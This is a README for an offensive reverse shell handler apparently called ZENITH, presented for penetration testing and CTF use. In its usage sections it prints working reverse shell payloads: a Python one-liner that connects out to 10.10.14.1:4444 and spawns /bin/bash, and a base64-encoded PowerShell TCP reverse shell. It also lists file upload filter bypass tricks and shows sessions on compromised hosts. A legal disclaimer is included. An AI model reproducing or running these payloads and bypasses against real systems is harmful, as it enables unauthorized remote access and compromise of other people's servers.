
<!--
╔═══════════════════════════════════════════════════════════════════════════════╗
║                                                                               ║
║   ███████╗███████╗███╗   ██╗██╗████████╗██╗  ██╗                            ║
║   ╚══███╔╝██╔════╝████╗  ██║██║╚══██╔══╝██║  ██║                            ║
║     ███╔╝ █████╗  ██╔██╗ ██║██║   ██║   ███████║                            ║
║    ███╔╝  ██╔══╝  ██║╚██╗██║██║   ██║   ██╔══██║                            ║
║   ███████╗███████╗██║ ╚████║██║   ██║   ██║  ██║                            ║
║   ╚══════╝╚══════╝╚═╝  ╚═══╝╚═╝   ╚═╝   ╚═╝  ╚═╝                            ║
║                                                                               ║
║   Advanced Reverse Shell Handler - Professional Grade                         ║
║   Version: 5.1 | Author: Sharat S Unnithan                                    ║
║   LinkedIn: https://www.linkedin.com/in/sharat-s-unnithan-b363852a7/         ║
║                                                                               ║
╚═══════════════════════════════════════════════════════════════════════════════╝
-->

<div align="center">

# 🚀 ZENITH - Advanced Reverse Shell Handler

![Version](https://img.shields.io/badge/version-5.1-blue?style=for-the-badge&logo=github)
![Python](https://img.shields.io/badge/python-3.8+-green?style=for-the-badge&logo=python)
![License](https://img.shields.io/badge/license-MIT-yellow?style=for-the-badge&logo=opensource)
![Platform](https://img.shields.io/badge/platform-Linux%20%7C%20macOS%20%7C%20Windows-blue?style=for-the-badge&logo=linux)
![Kali](https://img.shields.io/badge/Kali-Linux-557C94?style=for-the-badge&logo=kalilinux)

[![GitHub stars](https://img.shields.io/github/stars/SHARAT-S-UNNITHAN/zenith?style=social)](https://github.com/SHARAT-S-UNNITHAN/zenith/stargazers)
[![GitHub forks](https://img.shields.io/github/forks/SHARAT-S-UNNITHAN/zenith?style=social)](https://github.com/SHARAT-S-UNNITHAN/zenith/network/members)

</div>

---

## 📖 Table of Contents

- [⚡ Overview](#-overview)
- [✨ Features](#-features)
- [📋 Supported Languages](#-supported-languages)
- [📦 Installation](#-installation)
- [🚀 Usage](#-usage)
- [📖 Examples](#-examples)
- [💡 Upload Bypass Techniques](#-upload-bypass-techniques)
- [🛠️ Troubleshooting](#️-troubleshooting)
- [🛡️ Disclaimer](#️-disclaimer)
- [📄 License](#-license)
- [👤 Author](#-author)
- [🙏 Acknowledgments](#-acknowledgments)

---

## ⚡ Overview

**ZENITH** is a professional-grade reverse shell handler designed for penetration testing, CTF challenges, and security assessments. Built with simplicity and power in mind, it provides multi-session management, payload generation for 15+ languages, and smart upload bypass techniques.

> **"Why ZENITH?"** — Because like the peak, this tool rises above the rest with clean code, working payloads, and a professional user experience.

---

## ✨ Features

| Feature | Description |
|---------|-------------|
| 🎯 **Multi-Session Management** | Handle multiple reverse shells simultaneously |
| 🔄 **15+ Payload Languages** | PHP, Python, Bash, JSP, ASPX, Perl, Ruby, NodeJS, and more |
| 📁 **Smart Upload Bypass** | .phtml, .php5, double extension, null byte, GIF header |
| 🎨 **Clean Professional UI** | Colourful, easy-to-use interface |
| 📊 **Session Logging** | Record all commands and outputs |
| 🚀 **Universal Compatibility** | Works on any Linux, macOS, or Windows target |
| 💾 **Payload Saving** | Save payloads to files with any extension |
| 🔐 **Working Payloads** | Simple, proven payloads like Penelope |
| 🌐 **Cross-Platform** | Supports Linux, Windows, and macOS targets |

---

## 📋 Supported Languages

| Language | Command | Extensions | Platforms |
|----------|---------|------------|-----------|
| **PHP (system)** | `save php_system` | `.php`, `.phtml`, `.php5`, `.php4`, `.php3`, `.phar`, `.inc` | Linux, Windows |
| **PHP (exec)** | `save php_exec` | `.php`, `.phtml`, `.php5` | Linux, Windows |
| **PHP (webshell)** | `save php_webshell` | `.php` | Linux, Windows |
| **Python** | `save python` | `.py` | Linux, Windows, macOS |
| **Python (PTY)** | `save python_pty` | `.py` | Linux, macOS |
| **Bash** | `save bash` | `.sh`, `.bash` | Linux, macOS |
| **Bash (UDP)** | `save bash_udp` | `.sh` | Linux, macOS |
| **Bash (Netcat)** | `save bash_nc` | `.sh` | Linux, macOS |
| **Bash (Socat)** | `save bash_socat` | `.sh` | Linux, macOS |
| **Netcat (Linux)** | `save nc_linux` | `.sh` | Linux |
| **Netcat (Windows)** | `save nc_windows` | `.bat` | Windows |
| **PowerShell** | `save powershell` | `.ps1` | Windows |
| **JSP** | `save jsp` | `.jsp`, `.jspx` | Java/Tomcat |
| **ASPX** | `save aspx` | `.aspx`, `.ashx` | Windows/IIS |
| **Perl** | `save perl` | `.pl`, `.cgi` | Linux, Windows |
| **Ruby** | `save ruby` | `.rb` | Linux, Windows |
| **NodeJS** | `save nodejs` | `.js` | Linux, Windows |
| **Lua** | `save lua` | `.lua` | Linux, Windows |
| **AWK** | `save awk` | `.awk` | Linux |
| **Telnet** | `save telnet` | `.sh` | Linux |

---

## 📦 Installation

### **From GitHub (Recommended)**

```bash
# Clone the repository
git clone https://github.com/SHARAT-S-UNNITHAN/zenith.git
cd zenith

# Install dependencies
pip install -r requirements.txt

# Make executable
chmod +x zenith.py
```

### **Manual Installation**

```bash
# Download zenith.py
wget https://raw.githubusercontent.com/SHARAT-S-UNNITHAN/zenith/main/zenith.py

# Install dependencies
pip install colorama netifaces
```

---

## 🚀 Usage

### **Quick Start**

```bash
python3 zenith.py

# Enter your listening port
[?] Port [default: 4444]: 4444

# You'll see the listener active and available payloads
```

### **Saving Payloads**

```bash
# Save PHP payload with .phtml (bypass)
zenith> save php_system 192.168.1.100 4444 phtml
[+] Saved: shell_php_system.phtml
│  Target: 192.168.1.100:4444

# Save all PHP variants
zenith> saveall 192.168.1.100 4444
[+] Saved 9 PHP payloads

# Save Python payload
zenith> save python 192.168.1.100 4444
[+] Saved: shell_python.py

# Save Bash payload
zenith> save bash 192.168.1.100 4444
[+] Saved: shell_bash.sh

# Save PowerShell payload
zenith> save powershell 192.168.1.100 4444
[+] Saved: shell_powershell.ps1

# Save JSP payload
zenith> save jsp 192.168.1.100 4444
[+] Saved: shell_jsp.jsp
```

### **Session Management**

```bash
# List all sessions
zenith> sessions

📡 ACTIVE SESSIONS
ID         Target                Connected            Active
─────────────────────────────────────────────────────────────────
a1b2c3d4   10.10.10.5:57914      19:05:58             19:10:22
b2c3d4e5   192.168.1.50:44321    19:06:30             19:11:15

# Interact with a session
zenith> interact a1b2c3d4
zenith[a1b2c3d4]$ whoami
www-data

# Background a session
zenith[a1b2c3d4]$ background

# Kill a session
zenith> kill a1b2c3d4
[+] Session a1b2c3d4 killed
```

### **Full Command Reference**

| Command | Description |
|---------|-------------|
| `help` | Show help menu |
| `payloads` | Show all working payloads |
| `save <lang> <ip> <port> [ext]` | Save payload to file |
| `saveall <ip> <port>` | Save ALL PHP variants |
| `sessions` | List active sessions |
| `interact <id>` | Interact with session |
| `kill <id>` | Kill session |
| `killport` | Kill process using port |
| `clear` | Clear screen |
| `exit` | Exit ZENITH |

---

## 📖 Examples

### **Example 1: Web Application Pentest**

```bash
# 1. Find file upload vulnerability
# 2. Generate PHP payload with bypass
zenith> save php_system 10.10.14.1 4444 phtml

# 3. Upload and trigger
# 4. Get shell!
[+] New connection from 10.10.10.5:57914 [a1b2c3d4]
```

### **Example 2: CTF Challenge**

```bash
# 1. Generate Python payload
zenith> save python 10.10.14.1 4444

# 2. Execute on target
python3 -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("10.10.14.1",4444));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call(["/bin/bash","-i"])'

# 3. Get shell!
```

### **Example 3: Windows Target**

```bash
# 1. Generate PowerShell payload
zenith> save powershell 10.10.14.1 4444

# 2. Execute on Windows target
powershell -e JABjAGwAaQBlAG4AdAAgAD0AIABOAGUAdwAtAE8AYgBqAGUAYwB0ACAAUwB5AHMAdABlAG0ALgBOAGUAdAAuAFMAbwBjAGsAZQB0AHMALgBUAEMAUABDAGwAaQBlAG4AdAAoACIAMQAwAC4AMQAwAC4AMQA0AC4AMQAiACwANAA0ADQANAApADsAJABzAHQAcgBlAGEAbQAgAD0AIAAkAGMAbABpAGUAbgB0AC4ARwBlAHQAUwB0AHIAZQBhAG0AKAApADsAWwBiAHkAdABlAFsAXQBdACQAYgB5AHQAZQBzACAAPQAgADAALgAuADYANQA1ADMANQB8ACUAewAwAH0AOwB3AGgAaQBsAGUAKAAoACQAaQAgAD0AIAAkAHMAdAByAGUAYQBtAC4AUgBlAGEAZAAoACQAYgB5AHQAZQBzACwAIAAwACwAIAAkAGIAeQB0AGUAcwAuAEwAZQBuAGcAdABoACkAKQAgAC0AbgBlACAAMAApAHsAOwAkAGQAYQB0AGEAIAA9ACAARQB4AHAAcgBlAHMAcwBpAG8AbgA6ADoAUABvAHcAZQByAFMAaABlAGwAbAAuAEUAbgBjAG8AZABpAG4AZwAuAFUAbgBpAGMAbwBkAGUALgBHAGUAdABTAHQAcgBpAG4AZwAoACQAYgB5AHQAZQBzACwAIAAwACwAIAAkAGkAKQA7ACQAcwBlAG4AZABiAGEAYwBrACAAPQAgACgAaQBlAHgAIAAkAGQAYQB0AGEAIAAyAD4AJgAxACAAfAAgAE8AdQB0AC0AUwB0AHIAaQBuAGcAIAApADsAJABzAGUAbgBkAGIAYQBjAGsAMgAgAD0AIAAkAHMAZQBuAGQAYgBhAGMAawAgACsAIAAiAFAAUwAgACIAIAArACAAKABwAHcAZAApAC4AUABhAHQAaAAgACsAIAAiAD4AIAAiADsAJABzAGUAbgBkAGIAeQB0AGUAIAA9ACAAKABbAHQAZQB4AHQALgBlAG4AYwBvAGQAaQBuAGcAXQA6ADoAQQBTAEMASQBJACkALgBHAGUAdABCAHkAdABlAHMAKAAkAHMAZQBuAGQAYgBhAGMAawAyACkAOwAkAHMAdAByAGUAYQBtAC4AVwByAGkAdABlACgAJABzAGUAbgBkAGIAeQB0AGUALAAwACwAJABzAGUAbgBkAGIAeQB0AGUALgBMAGUAbgBnAHQAaAApADsAJABzAHQAcgBlAGEAbQAuAEYAbAB1AHMAaAAoACkAfQA7ACQAYwBsAGkAZQBuAHQALgBDAGwAbwBzAGUAKAApAA==

# 3. Get shell!
```

---

## 💡 Upload Bypass Techniques

| Technique | Example | Success Rate |
|-----------|---------|--------------|
| **Alternative Extensions** | `.phtml`, `.php5`, `.phar`, `.inc` | 🔥 High |
| **Double Extension** | `shell.php.jpg` | ✅ Medium |
| **Null Byte** | `shell.php%00.jpg` | ⚠️ Low (old PHP) |
| **GIF Header** | `GIF89a;<?php ... ?>` | ✅ Medium |
| **Case Manipulation** | `shell.PhP` | ✅ Medium |
| **Content-Type Spoof** | `Content-Type: image/jpeg` | ✅ Medium |
| **ZIP Payload** | `shell.php.zip` | ⚠️ Low |
| **XML Payload** | `shell.php.xml` | ⚠️ Low |

---

## 🛠️ Troubleshooting

### **Common Issues**

| Issue | Solution |
|-------|----------|
| **Port already in use** | Use `killport` command or choose a different port |
| **No connection received** | Check firewall, IP address, and trigger URL |
| **PHP file not executing** | Try different extension (.phtml, .php5) |
| **Session disconnects** | Use `pty` command to upgrade to PTY |

### **Quick Fixes**

```bash
# Kill process using port
zenith> killport

# Change port
zenith> port 5555

# Upgrade to PTY (from within shell)
zenith[0d2cd627]$ python3 -c 'import pty; pty.spawn("/bin/bash")'
```

---

## 🛡️ Disclaimer

<div align="center">
  
**⚠️ IMPORTANT LEGAL NOTICE ⚠️**

</div>

This tool is for **educational purposes** and **authorized penetration testing only**.

- ❌ **DO NOT** use this tool against systems you do not own
- ❌ **DO NOT** use this tool without explicit written permission
- ❌ **DO NOT** use this tool for illegal activities

**Unauthorized use is illegal and punishable by law.**

The author is **not responsible** for any misuse of this tool. By using this tool, you agree to:
1. Use it only on systems you own or have permission to test
2. Comply with all applicable laws and regulations
3. Take full responsibility for your actions

**Remember:** With great power comes great responsibility. Use this tool ethically and legally.

---

## 📄 License

MIT License - See [LICENSE](LICENSE) file for details.

```
MIT License

Copyright (c) 2024 Sharat S Unnithan

Permission is hereby granted, free of charge, to any person obtaining a copy
of this software and associated documentation files (the "Software"), to deal
in the Software without restriction, including without limitation the rights
to use, copy, modify, merge, publish, distribute, sublicense, and/or sell
copies of the Software, and to permit persons to whom the Software is
furnished to do so, subject to the following conditions:

The above copyright notice and this permission notice shall be included in all
copies or substantial portions of the Software.

THE SOFTWARE IS PROVIDED "AS IS", WITHOUT WARRANTY OF ANY KIND, EXPRESS OR
IMPLIED, INCLUDING BUT NOT LIMITED TO THE WARRANTIES OF MERCHANTABILITY,
FITNESS FOR A PARTICULAR PURPOSE AND NONINFRINGEMENT. IN NO EVENT SHALL THE
AUTHORS OR COPYRIGHT HOLDERS BE LIABLE FOR ANY CLAIM, DAMAGES OR OTHER
LIABILITY, WHETHER IN AN ACTION OF CONTRACT, TORT OR OTHERWISE, ARISING FROM,
OUT OF OR IN CONNECTION WITH THE SOFTWARE OR THE USE OR OTHER DEALINGS IN THE
SOFTWARE.
```

---

## 👤 Author

<div align="center">

### **Sharat S Unnithan**

[![LinkedIn](https://img.shields.io/badge/LinkedIn-Connect-blue?style=for-the-badge&logo=linkedin)](https://www.linkedin.com/in/sharat-s-unnithan-b363852a7/)
[![TryHackMe](https://img.shields.io/badge/TryHackMe-Top%201%25-red?style=for-the-badge&logo=tryhackme)](https://tryhackme.com/p/YOUR_USERNAME)
[![GitHub](https://img.shields.io/badge/GitHub-Follow-black?style=for-the-badge&logo=github)](https://github.com/SHARAT-S-UNNITHAN)

**🎯 Cybersecurity Enthusiast | Penetration Tester | CTF Player**

</div>

---

## 🙏 Acknowledgments

- **TryHackMe** - For the inspiration and learning platform
- **Penelope** - For the clean, working payload approach
- **Pentestmonkey** - For the classic reverse shell examples
- **The Cybersecurity Community** - For continuous learning and support

---

## 📊 Project Statistics

| Metric | Value |
|--------|-------|
| **Total Code** | 1,100+ lines |
| **Languages Supported** | 15+ |
| **Payload Types** | 25+ |
| **Bypass Techniques** | 8+ |
| **Files** | 15+ |
| **Version** | 5.1 |

---

<div align="center">

### ⭐ **If you found this tool useful, please star the repository!**

[![GitHub stars](https://img.shields.io/github/stars/SHARAT-S-UNNITHAN/zenith?style=social)](https://github.com/SHARAT-S-UNNITHAN/zenith/stargazers)

---

**Built with ❤️ for the cybersecurity community**

**Happy Hacking! 🚀**

</div>
